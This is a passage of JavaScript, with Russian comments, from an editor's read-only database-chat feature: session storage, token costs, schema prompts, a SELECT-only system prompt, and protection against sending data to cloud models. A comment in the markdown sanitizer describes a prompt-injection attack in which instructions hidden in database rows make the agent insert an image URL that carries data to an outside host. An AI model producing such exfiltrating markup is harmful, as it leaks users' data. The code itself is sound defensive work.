        if (d.onlyB && d.onlyB.length) { const m = await lite.db.tableMeta(targetId, schema, table); const types = {}; if (!m.error) for (const c of m.columns) types[c.name] = c; for (const col of d.onlyB) { const c = types[col]; out.push(`ALTER TABLE ${qual(schema, table)} ADD COLUMN ${qIdent(col)} ${c ? c.type : 'text'}${c && !c.nullable ? ' NOT NULL' : ''};`); } }
        if (d.onlyA && d.onlyA.length) for (const col of d.onlyA) out.push(`-- ALTER TABLE ${qual(schema, table)} DROP COLUMN ${qIdent(col)};  -- есть только в текущей БД`);
      }
    }
    return out.join('\n');
  }

  // ============================================================ AI-DB (read-only chat with the database)
  let setWsViewFn = null;   // set by renderDbWorkspace so cards can switch back to «Рабочий стол»
  // per-connection chat: несколько именованных сессий (создать/переключить/удалить).
  // session = { id, title, ts, messages[], _busy, _reqId, _streamEl }  (underscore = runtime-only)
  // Транскрипты лежат в ~/.LiteEditorAI/dbai/<connId>.json (см. dbai:sessionsGet/Set), а не в dbUi:
  // там они переписывались целиком при каждом сохранении раскладки модуля.
  const aiLoaded = new Set();       // connId, для которых транскрипт уже прочитан с диска
  // connId, чей файл истории не прочитался (права, EMFILE): чат показываем, но на диск не пишем —
  // раньше первое же сообщение записывало новую пустую сессию поверх всей истории чатов с базой.
  const aiReadFailed = new Set();
  const aiSaveTimers = new Map();   // connId → таймер отложенной записи
  const AI_KEEP_MSGS = 200;         // сколько последних сообщений сессии храним на диске
  function aiNewSessionObj() { return { id: 's-' + Date.now().toString(36) + '-' + (++aiSeq), title: 'Новый чат', ts: Date.now(), pinned: false, systemNote: '', pinTables: [], extraConns: [], usage: null, messages: [] }; }
  function aiStateFromSaved(saved) {
    const list = (saved && Array.isArray(saved.sessions) ? saved.sessions : []).filter(Boolean);
    const sessions = list.length
      ? list.map((s) => ({ id: s.id, title: s.title, ts: s.ts, pinned: !!s.pinned, systemNote: s.systemNote || '', pinTables: s.pinTables || [], extraConns: s.extraConns || [], usage: s.usage || null, messages: s.messages || [] }))
      : [aiNewSessionObj()];
    let activeId = (saved && saved.activeId) || sessions[0].id;
    if (!sessions.some((s) => s.id === activeId)) activeId = sessions[0].id;
    return { sessions, activeId, agent: (dbUi.aiAgent || 'claude') };
  }
  // читаем транскрипт с диска; если его нет — забираем данные из старого места (dbUi) и переносим
  async function aiLoadSessions(connId) {
    if (aiLoaded.has(connId)) return;
    const r = await lite.dbai.sessionsGet(connId);
    const readErr = r && r.error ? String(r.error) : null;
    if (readErr) { aiReadFailed.add(connId); toast(t('Не прочитать историю чатов: {0} — новые сообщения не сохранятся до повторного открытия окна', readErr), { kind: 'err', ttl: 9000 }); }
    else aiReadFailed.delete(connId);
    let saved = (r && !readErr && Array.isArray(r.sessions)) ? r : null;
    let migrated = false;
    if (!saved && !readErr) {
      const legacy = (dbUi.aiSessions && dbUi.aiSessions[connId]) || null;
      if (legacy && legacy.length) { saved = { sessions: legacy, activeId: (dbUi.aiActive || {})[connId] || null }; migrated = true; }
    }
    aiLoaded.add(connId);
    if (saved) aiChats.set(connId, aiStateFromSaved(saved));
    if (migrated) {
      delete dbUi.aiSessions[connId];
      if (dbUi.aiActive) delete dbUi.aiActive[connId];
      if (dbUi.aiSessions && !Object.keys(dbUi.aiSessions).length) delete dbUi.aiSessions;
      if (dbUi.aiActive && !Object.keys(dbUi.aiActive).length) delete dbUi.aiActive;
      saveDbUi();
      const res = await lite.dbai.sessionsSet(connId, aiSerializeState(aiChats.get(connId)));
      if (!res || !res.ok) toast('Не удалось перенести историю чатов в файл' + (res && res.error ? ': ' + res.error : ''), { kind: 'err' });
    }
  }
  function aiData() {
    let d = aiChats.get(dbActiveId);
    if (!d) { d = aiStateFromSaved(null); aiChats.set(dbActiveId, d); }
    return d;
  }
  function aiSession() { const d = aiData(); let s = d.sessions.find((x) => x.id === d.activeId); if (!s) { s = d.sessions[0]; d.activeId = s.id; } return s; }
  // «Авто-вывод»: звать ли модель за отчётом сразу после выполнения запроса (по умолчанию — да)
  const aiAutoReport = () => dbUi.aiAutoReport !== false;
  // ── расход токенов по сессии: приходит от провайдера (stream_options.include_usage), цена —
  // из прайса выбранной модели. CLI-агенты счётчиков не отдают, поэтому у них бейджа не будет.
  function aiModelCost(model, inTok, outTok) {
    const m = (aiProviders().openrouter.models || []).find((x) => x.id === model);
    if (!m || !m.pricing) return 0;
    return inTok * (+m.pricing.prompt || 0) + outTok * (+m.pricing.completion || 0);
  }
  function aiAddUsage(st, model, usage) {
    const inTok = +(usage.prompt_tokens ?? usage.input_tokens ?? 0) || 0;
    const outTok = +(usage.completion_tokens ?? usage.output_tokens ?? 0) || 0;
    if (!inTok && !outTok) return;
    const u = st.usage || (st.usage = { in: 0, out: 0, cost: 0 });
    u.in += inTok; u.out += outTok;
    const cost = usage.cost != null ? (+usage.cost || 0) : aiModelCost(model, inTok, outTok);
    u.cost += cost;
  }
  function aiUsageText(u) { return `${humanCount(u.in + u.out)} ток.` + (u.cost ? ` · $${u.cost < 0.01 ? u.cost.toFixed(4) : u.cost.toFixed(2)}` : ''); }
  function aiSyncUsage(host) {
    const st = aiSession(); const badge = host.querySelector('.db-ai-usage');
    if (!badge) { if (st.usage) renderAiChat(host); return; }   // бейджа ещё нет — покажем его полным рендером
    badge.textContent = st.usage ? aiUsageText(st.usage) : '';
  }
  // Внешний агент = всё, кроме Ollama/LM Studio на локальном адресе: CLI claude/codex/agy тоже
  // отправляют промпт в облако своего вендора, поэтому «локальным» считается только свой сервер.
  function agentIsCloud(agentId) {
    const ag = parseAgentId(agentId);
    if (ag.kind !== 'ollama' && ag.kind !== 'lmstudio') return true;
    const ep = providerEndpoint(ag.kind);
    let hostname;
    try { hostname = new URL(ep.base).hostname; } catch (_) { return true; }   // адрес не разобрали — считаем внешним
    return !['localhost', '127.0.0.1', '::1', '[::1]', '0.0.0.0'].includes(hostname);
  }
  // данные (строки результата и примеры значений) наружу не отдаём
  // conn — база, ЧЬИ данные уходят (запрос «-- @db» идёт на соседнюю, и решает её флаг, а не активной)
  function aiDataWithheld(conn = dbActiveConn) { return !!(conn && conn.noCloud) && agentIsCloud(aiData().agent); }
  const aiConnById = (id) => (id && id !== dbActiveId ? dbConnsList.find((c) => c.id === id) : null) || dbActiveConn;
  function serializeAiMsg(m) {
    if (m.role === 'result') return { role: 'result', sql: m.sql, chart: m.chart || null, note: m.note || '', connId: m.connId || null, connName: m.connName || '', columns: m.columns || null, colTypes: m.colTypes || null, rows: m.rows ? m.rows.slice(0, 200) : null, rowsTrunc: !!(m.rows && m.rows.length > 200), error: m.error || null, summary: m.summary || '' };
    return { role: m.role, text: m.text || '' };
  }
  function aiSerializeState(d) {
    return {
      activeId: d.activeId,
      sessions: d.sessions.map((s) => ({
        id: s.id, title: s.title, ts: s.ts, pinned: !!s.pinned, systemNote: s.systemNote || '',
        pinTables: s.pinTables || [], extraConns: s.extraConns || [], usage: s.usage || null,
        messages: (s.messages || []).slice(-AI_KEEP_MSGS).map(serializeAiMsg),
      })),
    };
  }
  // запись отложенная: aiPersist зовут после каждого чанка диалога, а файл писать столько раз незачем
  // connId — подключение, чей диалог изменился. По умолчанию активное, но ответ агента и результат
  // запроса приходят асинхронно: переключился на другую базу, пока шёл поток, — сохранять надо ту,
  // где идёт диалог, иначе последний ответ жил бы только в памяти и терялся при закрытии окна.
  function aiPersist(connId = dbActiveId) {
    const d = aiChats.get(connId);
    if (!d || !aiLoaded.has(connId) || aiReadFailed.has(connId)) return;   // до загрузки (или в нечитаемый файл) не пишем — затёрли бы историю на диске
    const prev = aiSaveTimers.get(connId); if (prev) clearTimeout(prev);
    aiSaveTimers.set(connId, setTimeout(() => { aiSaveTimers.delete(connId); void aiFlush(connId); }, 400));
  }
  // никогда не отклоняется: зовут её и из «закрываем панель», где обрабатывать отказ уже некому
  async function aiFlush(connId) {
    const d = aiChats.get(connId); if (!d || !aiLoaded.has(connId) || aiReadFailed.has(connId)) return;
    try {
      const r = await lite.dbai.sessionsSet(connId, aiSerializeState(d));
      if (!r || !r.ok) toast('Не удалось сохранить историю чата' + (r && r.error ? ': ' + r.error : ''), { kind: 'err' });
    } catch (e) { toast('Не удалось сохранить историю чата: ' + (e && e.message ? e.message : e), { kind: 'err' }); }
  }
  function aiAbortSession(s) {
    if (!s) return;
    if (typeof s._cancel === 'function') { try { s._cancel(); } catch (_) {} return; }
    if (s._reqId) { try { lite.dbai.abort(s._reqId); } catch (_) {} s._reqId = null; }
    s._busy = false;
  }
  function aiSessTitle(s) { if (s.title && s.title !== 'Новый чат') return s.title; const u = (s.messages || []).find((m) => m.role === 'user'); return (u && u.text) ? u.text.slice(0, 40) : 'Новый чат'; }
  function aiNewSession(host) { const d = aiData(); aiAbortSession(aiSession()); const s = aiNewSessionObj(); d.sessions.unshift(s); d.activeId = s.id; aiPersist(); renderAiChat(host); }
  function aiSwitchSession(host, id) { const d = aiData(); aiAbortSession(aiSession()); d.activeId = id; aiPersist(); renderAiChat(host); }
  function aiDeleteSession(host, id) {
    const d = aiData(); const i = d.sessions.findIndex((x) => x.id === id); if (i < 0) return;
    aiAbortSession(d.sessions[i]);
    d.sessions.splice(i, 1);
    if (!d.sessions.length) d.sessions.push(aiNewSessionObj());
    if (d.activeId === id) d.activeId = d.sessions[Math.max(0, i - 1)].id;
    aiPersist(); renderAiChat(host);
  }
  function aiTyping() { const w = el('div', 'db-ai-typing'); w.append(el('span', 'db-ai-dot'), el('span', 'db-ai-dot'), el('span', 'db-ai-dot')); return w; }
  const AI_SUGGEST = ['Какие таблицы есть в базе и сколько в них строк?', 'Покажи поля таблицы …', 'Сделай срез: топ-10 по …', 'Сколько записей за последний месяц?'];

  // ── схема для агента: подробно — то, что нужно сейчас; остальное — списком имён.
  // Слепая обрезка по объёму отрезала бы как раз нужную таблицу на большой базе, поэтому
  // подробности получают закреплённые + упомянутые в диалоге таблицы, а дальше — сколько влезет.
  const AI_SCHEMA_BUDGET = 16000;
  function aiTableBlock(key, fkBy, est) {
    const cols = dbColsCache || {};
    const { samples, comments } = aiExtras();
    const withheld = aiDataWithheld();   // примеры значений — это данные, во внешнюю модель их не отдаём
    const tail = (cn) => {
      const v = withheld ? null : samples[key + '.' + cn]; const cm = comments[key + '.' + cn];
      return (cm ? ` — ${cm}` : '') + (v && v.length ? ` (значения: ${v.join(', ')})` : '');
    };
    const meta = metaCache.get(key); const rc = est[key]; const tcm = comments[key];
    const out = [`\n## ${key}${rc != null && rc >= 0 ? ` (~${humanCount(rc)} строк)` : ''}${tcm ? ` — ${tcm}` : ''}`];
    if (meta && meta.columns) { for (const c of meta.columns) out.push(`- ${c.name} ${c.type || ''}${c.pk ? ' PK' : ''}${c.fk ? ` FK→${c.fk.table}.${c.fk.column}` : ''}${c.nullable === false ? ' NOT NULL' : ''}`.trim() + tail(c.name)); }
    else { for (const cn of cols[key] || []) { const fk = fkBy.get(key + '.' + cn); out.push(`- ${cn}${fk ? ` FK→${fk}` : ''}${tail(cn)}`); } }
    return out.join('\n');
  }
  function aiBareName(key) { const i = key.indexOf('.'); return i < 0 ? key : key.slice(i + 1); }
  // таблицы, названные в диалоге (по словам — дёшево и точнее регулярок по каждому имени)
  function aiMentionedTables(st, keys) {
    const text = ((st && st.messages) || []).map((m) => (m.role === 'result' ? (m.sql || '') : (m.text || ''))).join('\n').toLowerCase();
    if (!text) return new Set();
    const words = new Set(text.match(/[a-zA-Z_][a-zA-Z0-9_]*/g) || []);
    return new Set(keys.filter((k) => words.has(aiBareName(k).toLowerCase()) || words.has(k.toLowerCase())));
  }
  function buildAiSchemaDoc(st) {
    const dialect = dbActiveConn ? dbActiveConn.type : 'postgres';
    const head = [`СУБД/диалект: ${DB_TYPES[dialect] || dialect}`];
    const fkBy = new Map();
    for (const r of (dbRelationsCache || [])) { const k = (r.fromSchema ? r.fromSchema + '.' : '') + r.fromTable + '.' + r.fromColumn; fkBy.set(k, `${r.toTable}.${r.toColumn}`); }
    const est = (dbObjectsCache && dbObjectsCache.rowEstimates) || {};
    const cols = dbColsCache || {};
    const keys = Object.keys(cols).sort();
    if (!keys.length) return head.join('\n') + '\n(схема ещё читается)';
    const pinned = new Set(((st && st.pinTables) || []).filter((k) => cols[k]));
    const mentioned = aiMentionedTables(st, keys);
    const priority = (k) => (pinned.has(k) ? 0 : mentioned.has(k) ? 1 : 2);
    const order = keys.slice().sort((a, b) => priority(a) - priority(b) || a.localeCompare(b));
    const blocks = []; const rest = [];
    let used = 0;
    for (const key of order) {
      const block = aiTableBlock(key, fkBy, est);
      // приоритетные (закреплённые/упомянутые) кладём всегда, остальные — пока есть бюджет;
      // жёсткий потолок вдвое выше бюджета — на случай, когда закреплена половина базы
      if ((priority(key) < 2 && used < AI_SCHEMA_BUDGET * 2) || used + block.length <= AI_SCHEMA_BUDGET) { blocks.push(block); used += block.length; }
      else {
        const rc = est[key];
        rest.push(`${key} (${rc != null && rc >= 0 ? `~${humanCount(rc)} строк, ` : ''}${(cols[key] || []).length} колонок)`);
      }
    }
    const parts = [...head];
    parts.push(`Таблиц всего: ${keys.length}. Подробная структура ниже — для ${blocks.length}.`);
    parts.push(...blocks.sort());
    if (rest.length) {
      parts.push(`\n=== ОСТАЛЬНЫЕ ТАБЛИЦЫ (только имена) ===`);
      parts.push(rest.sort().join('\n'));
      parts.push('\nНужна структура какой-то из них — запроси её строкой «@schema <таблица> [<таблица2> …]» и дождись ответа приложения, НЕ придумывай колонки.');
    }
    return parts.join('\n');
  }
  // Единый источник промпта: системная часть + ходы диалога. CLI-агенты получают всё одной
  // строкой (у них нет ролей), API-провайдеры — нормальный messages[] с ролью system.
  function buildAiParts(st) {
    const dialect = dbActiveConn ? (DB_TYPES[dbActiveConn.type] || dbActiveConn.type) : 'SQL';
    const sys = [
      'Ты — ассистент-аналитик базы данных, работающий СТРОГО НА ЧТЕНИЕ.',
      'Тебе дана структура всех таблиц. Помогай пользователю получать данные и понятные отчёты.',
      'ЖЁСТКИЕ ПРАВИЛА:',
      '1) НИКОГДА не предлагай изменяющие запросы (INSERT/UPDATE/DELETE/DROP/ALTER/CREATE/TRUNCATE/GRANT/REVOKE/MERGE). Только SELECT / WITH / EXPLAIN.',
      `2) Диалект — ${dialect}: используй его синтаксис и правильное экранирование идентификаторов.`,
      '3) Если для ответа нужен запрос — выведи РОВНО ОДИН SQL в блоке ```sql … ```. Запрос будет показан пользователю и выполнен ТОЛЬКО после подтверждения. НЕ выдумывай результаты заранее, дождись данных.',
      '4) Ставь разумный LIMIT (напр. 200), если строк может быть много (кроме агрегатов COUNT/SUM/AVG/GROUP BY).',
      '5) ГРАФИКИ. Когда нужен график — добавь спецификацию в исполняемом блоке ```chart с JSON:',
      '   ```chart',
      '   {"type":"bar","x":"<колонка_меток>","y":["<числовая_колонка>"],"title":"<заголовок>"}',
      '   ```',
      '   Типы: bar, line, area, horizontalBar, pie, doughnut, radar, scatter. y — массив из 1+ ЧИСЛОВЫХ колонок (несколько = серии; для pie/doughnut/scatter берётся первая). Имена x/y — как столбцы в SELECT. Приложение само нарисует КАРТИНКУ (Chart.js, есть «Скачать PNG») по данным последнего выполненного запроса. Блок ```chart можно дать в том же сообщении с ```sql, ИЛИ отдельным сообщением уже ПОСЛЕ того, как увидишь результат. НЕ описывай график словами и не рисуй ASCII — только блок ```chart. (Альтернатива одной строкой: @chart bar x=col y=col1,col2.)',
      '6) ВЫБОР ФОРМАТА. Если пользователь НЕ указал формат, но ответ хорошо смотрелся бы графиком/таблицей — спроси формат через @ask с вариантами: «Текстом», «Таблицей» (если уместно), «Графиком». После выбора выдай нужное (для графика — SELECT + @chart). Если формат очевиден (короткий факт → текст; набор строк → таблица) — не спрашивай, выдай сразу.',
      '7) Если вопрос чисто справочный (например «какие поля у таблицы»), отвечай ТЕКСТОМ по схеме без запроса.',
      '8) После выполнения запроса тебе вернут результат (колонки + строки). Тогда дай краткий понятный вывод/отчёт на русском (markdown: заголовки, списки, выделения). Не дублируй всю таблицу — она уже показана пользователю.',
      '9) ОШИБКА СУБД. Если запрос упал — прочитай текст ошибки, одной строкой объясни причину и СРАЗУ дай исправленный запрос новым блоком ```sql. Не повторяй тот же запрос и не проси пользователя чинить самому.',
      '10) Если тебе не хватает данных или вопрос неоднозначен — НЕ ГАДАЙ. Задай уточняющий вопрос пользователю строго в формате (каждая директива с новой строки):',
      '@ask <твой короткий вопрос>     — если нужно выбрать ОДИН вариант;',
      '@askmulti <твой вопрос>         — если можно выбрать НЕСКОЛЬКО вариантов;',
      'затем перечисли варианты, каждый с новой строки:',
      '@opt <вариант 1>',
      '@opt <вариант 2>',
      'Каждый @opt — короткий вариант (1–6 слов). Приложение само добавит поле «Свой ответ» и кнопку «Отправить» — их указывать не нужно. Используй этот механизм всегда, когда требуется уточнение.',
      '',
      ...(st.systemNote ? ['=== ИНСТРУКЦИЯ ПОЛЬЗОВАТЕЛЯ ДЛЯ ЭТОЙ СЕССИИ (соблюдать всегда) ===', st.systemNote, ''] : []),
      '=== СТРУКТУРА БД ===',
      buildAiSchemaDoc(st),
      aiExtraSchemaDoc(st),
    ].join('\n');
    const turns = [];
    for (const m of st.messages) {
      if (m.role === 'assistant' && m.streaming) continue;   // placeholder текущего ответа
      if (m.role === 'user') turns.push({ role: 'user', text: m.text || '' });
      else if (m.role === 'assistant') turns.push({ role: 'assistant', text: m.text || '' });
      else if (m.role === 'result') {
        const resConn = aiConnById(m.connId);
        let summaryText = m.summary || '';
        if (aiDataWithheld(resConn)) {
          const prefix = m.connName ? `База: ${m.connName}\n` : '';
          summaryText = prefix + aiResultSummary(m.sql || '', m.error ? { error: m.error } : { columns: m.columns || [], rows: m.rows || [] }, resConn);
        }
        turns.push({ role: 'user', text: `[РЕЗУЛЬТАТ ВЫПОЛНЕНИЯ ЗАПРОСА]:\n${summaryText}` + (m.note ? `\n[ИНСТРУКЦИЯ ПОЛЬЗОВАТЕЛЯ К ОТЧЁТУ]: ${m.note}` : '') });
      }
    }
    return { sys, turns };
  }
  function buildAiPrompt(st) {
    const { sys, turns } = buildAiParts(st);
    const convo = turns.map((t) => (t.role === 'user' ? `\n[ПОЛЬЗОВАТЕЛЬ]:\n${t.text}` : `\n[ТЫ]:\n${t.text}`)).join('\n');
    return sys + '\n\n=== ДИАЛОГ ===' + convo + '\n\n[ТЫ]:';
  }
  function buildAiMessages(st) {
    const { sys, turns } = buildAiParts(st);
    const msgs = [{ role: 'system', content: sys }];
    for (const t of turns) msgs.push({ role: t.role, content: t.text });
    if (msgs.length === 1) msgs.push({ role: 'user', content: '' });
    return msgs;
  }
  function aiResultSummary(sql, r, conn) {
    if (!r || r.error) return `Ошибка выполнения: ${(r && r.error) || 'неизвестно'}\nSQL: ${sql}`;
    const cols = r.columns || [], rows = r.rows || [];
    let s = `Запрос вернул строк: ${rows.length}. Колонки: ${cols.join(', ')}.`;
    // подключение помечено «не отправлять данные наружу», а агент внешний → отдаём только структуру
    if (aiDataWithheld(conn)) return s + '\nСами строки не передаются: подключение помечено «не отправлять данные во внешние модели». Делай выводы по структуре и агрегатам (COUNT/SUM/AVG), запрашивая их отдельными запросами.';
    if (rows.length) {
      const sample = rows.slice(0, 30).map((row) => cols.map((_, i) => { const v = fmtVal(row[i]); return v == null ? 'NULL' : v; }).join(' | ')).join('\n');
      s += `\nДанные (до 30 строк):\n${cols.join(' | ')}\n${sample}`;
      if (rows.length > 30) s += `\n… ещё ${rows.length - 30} строк`;
    }
    return s.slice(0, 8000);
  }
  // best-effort resolution of a chart spec against actual result columns (never silently drop)
  function resolveChartSpec(columns, colTypes, spec) {
    const norm = (s) => String(s == null ? '' : s).toLowerCase().replace(/[^a-z0-9]/g, '');
    const find = (name) => {
      if (name == null) return null;
      let i = columns.indexOf(name); if (i >= 0) return columns[i];
      const lc = String(name).toLowerCase(); i = columns.findIndex((c) => c.toLowerCase() === lc); if (i >= 0) return columns[i];
      const n = norm(name); i = columns.findIndex((c) => norm(c) === n); return i >= 0 ? columns[i] : null;
    };
    const numericCols = columns.filter((c, i) => colTypes ? colTypes[i] === 'number' : true);
    let x = find(spec.x) || columns[0];
    let ys = (Array.isArray(spec.y) ? spec.y : [spec.y]).map(find).filter(Boolean);
    if (!ys.length) { ys = numericCols.filter((c) => c !== x).slice(0, 1); if (!ys.length) ys = [columns.find((c) => c !== x) || columns[0]]; }
    return { type: normChartType(spec.type), x, y: ys, title: spec.title || '' };
  }
  // parse assistant text → [{type:'md',text} | {type:'sql',sql,chart} | {type:'chart',chart} | {type:'ask',ask}]
  function parseAssistant(text) {
    text = String(text || '');
    let chart = null;
    // preferred: an executable ```chart JSON block ; fallback: a one-line @chart directive
    const fence = text.match(/```chart\s*([\s\S]*?)```/i);
    if (fence) { try { const j = JSON.parse(fence[1].trim()); chart = { type: j.type, x: j.x, y: Array.isArray(j.y) ? j.y : [j.y].filter((v) => v != null), title: j.title || '' }; } catch (_) {} text = text.replace(fence[0], ''); }
    if (!chart) { const cm = text.match(/@chart\s+(\w[\w-]*)\s+x=(\S+)\s+y=(\S+)(?:\s+title=([^\n]+))?/i); if (cm) { chart = { type: cm[1], x: cm[2], y: cm[3].split(',').map((s) => s.trim()).filter(Boolean), title: (cm[4] || '').trim() }; text = text.replace(cm[0], ''); } }
    // schema request: «@schema users public.orders» → приложение подставит структуру и переспросит
    let schemaReq = null;
    const schM = text.match(/^[ \t>*-]*@schema[:\s]+(.+)$/im);
    if (schM) {
      const names = schM[1].split(/[\s,;]+/).map((s) => s.replace(/[`"'.,]+$/g, '').replace(/^[`"']+/, '')).filter(Boolean);
      if (names.length) schemaReq = names;
      text = text.replace(/^[ \t>*-]*@schema[:\s]+.*$/gim, '');
    }
    // clarification directive: @ask (single) / @askmulti (multiple) + @opt lines
    let ask = null;
    const askM = text.match(/^[ \t>*-]*@(askmulti|ask)[:\s]+(.+)$/im);
    if (askM) {
      const opts = []; const re = /^[ \t>*-]*@opt[:\s]+(.+)$/gim; let mm;
      while ((mm = re.exec(text))) opts.push(mm[1].trim());
      ask = { question: askM[2].trim(), options: opts, multi: askM[1].toLowerCase() === 'askmulti' };
      text = text.replace(/^[ \t>*-]*@(?:askmulti|ask)[:\s]+.*$/im, '').replace(/^[ \t>*-]*@opt[:\s]+.*$/gim, '');
    }
    const parts = []; const re = /```sql\s*([\s\S]*?)```/gi; let last = 0, m, attached = false;
    while ((m = re.exec(text))) { if (m.index > last) parts.push({ type: 'md', text: text.slice(last, m.index) }); parts.push({ type: 'sql', sql: m[1].trim(), chart: attached ? null : chart }); attached = true; last = re.lastIndex; }
    if (last < text.length) parts.push({ type: 'md', text: text.slice(last) });
    if (ask) parts.push({ type: 'ask', ask });
    if (schemaReq) parts.push({ type: 'schema', tables: schemaReq });
    if (chart && !attached) parts.push({ type: 'chart', chart });   // standalone → render from last result
    return parts;
  }
  // render agent markdown to sanitized HTML (defense-in-depth: CSP blocks scripts, we still
  // strip dangerous tags / on*-handlers / non-allowlisted URL schemes — same pattern as openrouter.js).
  // Внешние картинки (src http/https) тоже вырезаем: агент видит строки базы, и prompt-инъекция в
  // данных могла бы заставить его вставить ![](https://чужой.хост/?d=<данные>) — картинка загрузилась бы
  // сама, без единого клика, и унесла данные. Ссылки остаются: наружу они уходят только по клику.
  function sanitizeMdHtml(html) {
    const tpl = document.createElement('template'); tpl.innerHTML = html;
    // svg/math — тоже: <svg><image href="https://…"> грузится сам (href там разрешён как у ссылки),
    // а SMIL (<set attributeName="href" to=…>) меняет адрес в обход проверки атрибутов. poster/background
    // (<video poster>, <table background>) — такие же самозагружающиеся картинки мимо src.
    tpl.content.querySelectorAll('script,style,iframe,object,embed,link,meta,form,base,svg,math').forEach((n) => n.remove());
    tpl.content.querySelectorAll('*').forEach((n) => {
      [...n.attributes].forEach((a) => {
        const name = a.name.toLowerCase();
        if (name.startsWith('on') || name === 'srcset' || name === 'style' || name === 'poster' || name === 'background' || name === 'ping') { n.removeAttribute(a.name); return; }
        if (name === 'href' || name === 'src') {
          let proto; try { proto = new URL(a.value, location.href).protocol; } catch (_) { n.removeAttribute(a.name); return; }
          const ok = (name === 'src') ? ['data:'] : ['http:', 'https:', 'mailto:'];
          if (!ok.includes(proto)) n.removeAttribute(a.name);
        }
      });
    });
    return tpl.innerHTML;
  }
  function mdInto(node, src) {
    let html;
    try { html = marked.parse(String(src || ''), { gfm: true, breaks: true }); } catch (_) { node.textContent = src || ''; return; }
    node.innerHTML = sanitizeMdHtml(html);
  }

  // ── AI providers (global, shared by all DBs): CLI (claude/codex/agy) + OpenAI-compatible APIs
  //    (OpenRouter / Ollama / LM Studio). Config persists under STORE.dbaiProviders.
  function aiProviders() {
    const p = (STORE.dbaiProviders && typeof STORE.dbaiProviders === 'object') ? STORE.dbaiProviders : {};
    return {
      openrouter: { key: (p.openrouter && p.openrouter.key) || '', models: (p.openrouter && p.openrouter.models) || [] },
      ollama: { baseUrl: (p.ollama && p.ollama.baseUrl) || 'http://localhost:11434', models: (p.ollama && p.ollama.models) || [] },
      lmstudio: { baseUrl: (p.lmstudio && p.lmstudio.baseUrl) || 'http://localhost:1234', models: (p.lmstudio && p.lmstudio.models) || [] },
      antigravity: { models: (p.antigravity && p.antigravity.models) || [] },
    };
  }
  function saveProviders(cfg) { persist('dbaiProviders', cfg); }
  function parseAgentId(id) { const i = String(id).indexOf('::'); return i < 0 ? { kind: id, model: null } : { kind: id.slice(0, i), model: id.slice(i + 2) }; }
  function providerEndpoint(kind) {
    const c = aiProviders();
    if (kind === 'or') return { base: 'https://openrouter.ai/api/v1', key: c.openrouter.key };
    if (kind === 'ollama') return { base: c.ollama.baseUrl.replace(/\/+$/, '') + '/v1', key: '' };
    if (kind === 'lmstudio') return { base: c.lmstudio.baseUrl.replace(/\/+$/, '') + '/v1', key: '' };
    return null;
  }
  const aiEnabled = (list, id) => list.some((x) => x.id === id);
  // pricing/context сохраняем вместе с моделью — по ним считается стоимость сессии (иначе цену
  // пришлось бы каждый раз тянуть из каталога заново)
  function aiToggleModel(list, m, on) { const i = list.findIndex((x) => x.id === m.id); if (on) { if (i < 0) list.push({ id: m.id, name: m.name || m.id, pricing: m.pricing || null, context: m.context || 0 }); } else if (i >= 0) list.splice(i, 1); }
  function aiModelRow(m, list, cfg, extra) {
    const row = el('div', 'db-prov-mrow');
    const cb = el('input'); cb.type = 'checkbox'; cb.checked = aiEnabled(list, m.id); cb.onchange = () => { aiToggleModel(list, m, cb.checked); saveProviders(cfg); };
    const lab = el('label', 'db-prov-mcheck'); lab.appendChild(cb);
    const info = el('div', 'db-prov-minfo'); info.appendChild(el('div', 'db-prov-mname', m.name || m.id));
    if (extra) info.appendChild(el('div', 'db-prov-mmeta', extra)); else info.appendChild(el('div', 'db-prov-mmeta', m.id));
    row.append(lab, info); return row;
  }
  function aiOrPanel(cfg) {
    const wrap = el('div', 'db-prov-panel');
    const keyRow = el('div', 'db-prov-field'); keyRow.appendChild(el('label', null, 'API-ключ OpenRouter'));
    const keyIn = el('input', 'db-prov-input'); keyIn.type = 'password'; keyIn.placeholder = 'sk-or-…'; keyIn.value = cfg.openrouter.key || '';
    keyIn.onchange = () => { cfg.openrouter.key = keyIn.value.trim(); saveProviders(cfg); };
    keyRow.appendChild(keyIn); wrap.appendChild(keyRow);
    const bar = el('div', 'db-prov-bar'); const load = el('button', 'btn', 'Загрузить модели'); const search = el('input', 'db-prov-search'); search.placeholder = 'Фильтр моделей…'; const status = el('span', 'db-prov-status'); bar.append(load, search, status); wrap.appendChild(bar);
    const list = el('div', 'db-prov-list'); wrap.appendChild(list);
    let all = cfg.openrouter.models.slice();
    const draw = () => { const q = search.value.trim().toLowerCase(); list.innerHTML = ''; const shown = (q ? all.filter((m) => (m.id + ' ' + (m.name || '')).toLowerCase().includes(q)) : all).slice(0, 400); if (!shown.length) { list.appendChild(el('div', 'db-prov-empty', 'Нажмите «Загрузить модели»')); return; } for (const m of shown) { const meta = []; if (m.context) meta.push(Math.round(m.context / 1000) + 'k ctx'); if (m.pricing && m.pricing.prompt) meta.push('$' + (+m.pricing.prompt * 1e6).toFixed(2) + '/M in'); if (m.pricing && m.pricing.completion) meta.push('$' + (+m.pricing.completion * 1e6).toFixed(2) + '/M out'); list.appendChild(aiModelRow(m, cfg.openrouter.models, cfg, meta.join(' · '))); } };
    search.oninput = draw;
    load.onclick = async () => { const key = keyIn.value.trim(); if (!key) { status.textContent = 'нужен ключ'; return; } status.textContent = 'загрузка…'; const r = await lite.openrouter.models(key); if (r && r.models) { all = r.models; status.textContent = all.length + ' моделей'; draw(); } else { status.textContent = (r && r.error) || 'ошибка'; } };
    draw(); return wrap;
  }
  function aiLocalPanel(kind, cfg) {
    const def = cfg[kind]; const fallback = kind === 'ollama' ? 'http://localhost:11434' : 'http://localhost:1234';
    const wrap = el('div', 'db-prov-panel');
    wrap.appendChild(el('div', 'db-prov-hint', kind === 'ollama' ? 'Запустите Ollama (команда «ollama serve»), модели ставятся через «ollama pull <модель>». Адрес по умолчанию — http://localhost:11434.' : 'В LM Studio откройте вкладку Developer и нажмите «Start Server». Адрес по умолчанию — http://localhost:1234.'));
    const urlRow = el('div', 'db-prov-field'); urlRow.appendChild(el('label', null, 'Адрес сервера'));
    const urlIn = el('input', 'db-prov-input'); urlIn.placeholder = fallback; urlIn.value = def.baseUrl || fallback; urlIn.onchange = () => { def.baseUrl = urlIn.value.trim() || fallback; saveProviders(cfg); };
    urlRow.appendChild(urlIn); wrap.appendChild(urlRow);
    const bar = el('div', 'db-prov-bar'); const load = el('button', 'btn', 'Проверить и загрузить'); const status = el('span', 'db-prov-status'); bar.append(load, status); wrap.appendChild(bar);
    const list = el('div', 'db-prov-list'); wrap.appendChild(list);
